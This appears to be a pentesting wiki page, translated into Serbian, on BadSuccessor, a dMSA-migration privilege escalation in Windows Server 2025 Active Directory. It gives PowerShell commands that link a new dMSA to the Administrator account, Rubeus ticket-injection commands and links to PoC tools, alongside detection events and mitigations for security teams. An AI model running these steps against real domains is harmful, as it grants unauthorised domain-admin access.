# <span class="translation-source-anchor" id="badsuccessor-privilege-escalation-via-delegated-msa-migration-abuse"></span>BadSuccessor: ескалација привилегија злоупотребом делегиране миграције MSA налога

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Pregled

Делегирани управљани сервисни налози (**dMSA**) су наследници следеће генерације налога **gMSA** , који су уведени у Windows Server 2025.  Легитиман поступак миграције омогућава администраторима да замене *стари* налог (кориснички, рачунарски или сервисни налог) налогом dMSA, уз транспарентно очување дозвола.  Поступак је доступан преко PowerShell команди као што су `Start-ADServiceAccountMigration` и `Complete-ADServiceAccountMigration` и ослања се на два LDAP атрибута **dMSA објекта**:

* **`msDS-ManagedAccountPrecededByLink`** – *DN веза* ка замењеном (старом) налогу.
* **`msDS-DelegatedMSAState`**       – стање миграције (`0` = нема, `1` = у току, `2` = *довршена*).<sup>[[1]](#references)</sup>

Ако нападач може да креира **било који** dMSA унутар OU-а и директно манипулише тим двама атрибутима, LSASS и KDC ће третирати dMSA као *наследника* повезаног налога.  Када се нападач затим аутентификује као dMSA, **наслеђује све привилегије повезаног налога** – до нивоа **администратора домена** ако је повезан налог Administrator.<sup>[[1]](#references)</sup>

Ову технику је 2025. године Unit 42 назвао **BadSuccessor** . Microsoft јој је касније доделио ознаку **CVE-2025-53779** и објавио безбедносну исправку у **августу 2025.** Ова техника је и даље релевантна у незакрпљеним окружењима Windows Server 2025 и при провери опасног делегирања дозвола за OU.<sup>[[1]](#references)[[2]](#references)[[6]](#references)</sup>

На закрпљеним DC-овима, [двострана миграција dMSA налога](acl-persistence-abuse/BadSuccessor.md#bettersuccessor-after-the-kdc-patch) и даље може да изложи циљни налог ако нападач може и да уписује његове атрибуте миграције. Ово је ужи случај од првобитног напада на произвољан циљ.

### <span class="translation-source-anchor" id="attack-prerequisites"></span>Предуслови за напад

1. Налог коме је *дозвољено* да креира објекте унутар **организационе јединице (OU)** *и* који има бар једно од следећег:
   * `Create Child` → **`msDS-DelegatedManagedServiceAccount`** класа објекта
   * `Create Child` → **`All Objects`** (опште креирање)
2. Мрежна повезаност са LDAP-ом и Kerberos-ом (уобичајени сценарио са рачунаром придруженим домену / удаљени напад).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="enumerating-vulnerable-ous"></span>Проналажење рањивих OU-ова

Unit 42 је објавио помоћну PowerShell скрипту која рашчлањује безбедносне дескрипторе сваког OU-а и истиче потребне ACE-ове:<sup>[[1]](#references)</sup>

```powershell
Get-BadSuccessorOUPermissions.ps1 -Domain contoso.local
```

Испод површине, скрипта покреће пагинирану LDAP претрагу за `(objectClass=organizationalUnit)` и проверава сваки `nTSecurityDescriptor` да би пронашла

* `ADS_RIGHT_DS_CREATE_CHILD` (0x0001)
* `Active Directory Schema ID: 31ed51fa-77b1-4175-884a-5c6f3f6f34e8` (класа објекта *msDS-DelegatedManagedServiceAccount*)

## <span class="translation-source-anchor" id="exploitation-steps"></span>Кораци за експлоатацију

Kada se identifikuje OU u koji je moguće upisivati, napad zahteva još samo 3 LDAP upisa:<sup>[[1]](#references)</sup>

```powershell
# 1. Create a new delegated MSA inside the delegated OU
New-ADServiceAccount -Name attacker_dMSA \
                     -DNSHostName host.contoso.local \
                     -Path "OU=DelegatedOU,DC=contoso,DC=com"

# 2. Point the dMSA to the target account (e.g. Domain Admin)
Set-ADServiceAccount attacker_dMSA -Add \
    @{msDS-ManagedAccountPrecededByLink="CN=Administrator,CN=Users,DC=contoso,DC=com"}

# 3. Mark the migration as *completed*
Set-ADServiceAccount attacker_dMSA -Replace @{msDS-DelegatedMSAState=2}
```

Nakon replikacije, napadač može jednostavno da se **prijavi** kao `attacker_dMSA$` ili da zatraži Kerberos TGT – Windows će napraviti token *prethodnog* naloga.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="automation"></span>Automatizacija

Nekoliko javno dostupnih PoC alata obuhvata ceo tok rada, uključujući preuzimanje lozinke i upravljanje tiketima:

* SharpSuccessor (C#) – [https://github.com/logangoins/SharpSuccessor](https://github.com/logangoins/SharpSuccessor)<sup>[[3]](#references)</sup>
* BadSuccessor.ps1 (PowerShell) – [https://github.com/LuemmelSec/Pentest-Tools-Collection/blob/main/tools/ActiveDirectory/BadSuccessor.ps1](https://github.com/LuemmelSec/Pentest-Tools-Collection/blob/main/tools/ActiveDirectory/BadSuccessor.ps1)<sup>[[4]](#references)</sup>
* Modul NetExec – `badsuccessor` (Python) – [https://github.com/Pennyw0rth/NetExec](https://github.com/Pennyw0rth/NetExec)<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="post-exploitation"></span>Nakon eksploatacije

```powershell
# Request a TGT for the dMSA and inject it (Rubeus)
Rubeus asktgt /user:attacker_dMSA$ /password:<ClearTextPwd> /domain:contoso.local
Rubeus ptt /ticket:<Base64TGT>

# Access Domain Admin resources
dir \\DC01\C$
```

## <span class="translation-source-anchor" id="detection--hunting"></span>Detekcija i lov na pretnje

Omogućite **reviziju objekata** na OU-ovima i nadgledajte sledeće Windows bezbednosne događaje:<sup>[[1]](#references)[[2]](#references)</sup>

* **5137** – Kreiranje objekta **dMSA**
* **5136** – Izmena atributa **`msDS-ManagedAccountPrecededByLink`**
* **4662** – Promene određenih atributa
  * GUID `2f5c138a-bd38-4016-88b4-0ec87cbb4919` → `msDS-DelegatedMSAState`
  * GUID `a0945b2b-57a2-43bd-b327-4d112a4e8bd1` → `msDS-ManagedAccountPrecededByLink`
* **2946** – Izdavanje TGT-a za dMSA

Povezivanje događaja `4662` (izmena atributa), `4741` (kreiranje računara ili servisnog naloga) i `4624` (naknadna prijava) brzo otkriva aktivnost BadSuccessor. XDR rešenja kao što je **XSIAM** imaju ugrađene upite spremne za upotrebu (pogledajte reference).<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="mitigation"></span>Ублажавање ризика

* Primenite Microsoftovo bezbednosno ažuriranje za **CVE-2025-53779** i proverite nivo zakrpa na svakom kontroleru domena Windows Server 2025.<sup>[[6]](#references)</sup>
* Primenjujte princip **najmanjih privilegija** – upravljanje nalozima *servisa* delegirajte samo pouzdanim ulogama.
* Uklonite `Create Child` / `msDS-DelegatedManagedServiceAccount` iz OU-ova kojima to izričito nije potrebno.
* Nadgledajte gore navedene ID-jeve događaja i generišite upozorenja kada identiteti koji *nisu Tier 0* kreiraju ili menjaju dMSA naloge.

## <span class="translation-source-anchor" id="see-also"></span>Pogledajte i


{{#ref}}
golden-dmsa-gmsa.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [BadSuccessor: Zloupotreba dMSA-a za eskalaciju privilegija u Active Directory-ju – Akamai](https://www.akamai.com/blog/security-research/abusing-dmsa-for-privilege-escalation-in-active-directory)
- [2] [Unit42 – Када добри налози пођу по злу: злоупотреба делегираних управљаних сервисних налога](https://unit42.paloaltonetworks.com/badsuccessor-attack-vector/)
- [3] [SharpSuccessor PoC](https://github.com/logangoins/SharpSuccessor)
- [4] [BadSuccessor.ps1 – Колекција алата за тестирање пенетрације](https://github.com/LuemmelSec/Pentest-Tools-Collection/blob/main/tools/ActiveDirectory/BadSuccessor.ps1)
- [5] [NetExec модул BadSuccessor](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/badsuccessor.py)
- [6] [Microsoft centar za reagovanje na bezbednosne incidente – CVE-2025-53779](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-53779)

{{#include ../../banners/hacktricks-training.md}}
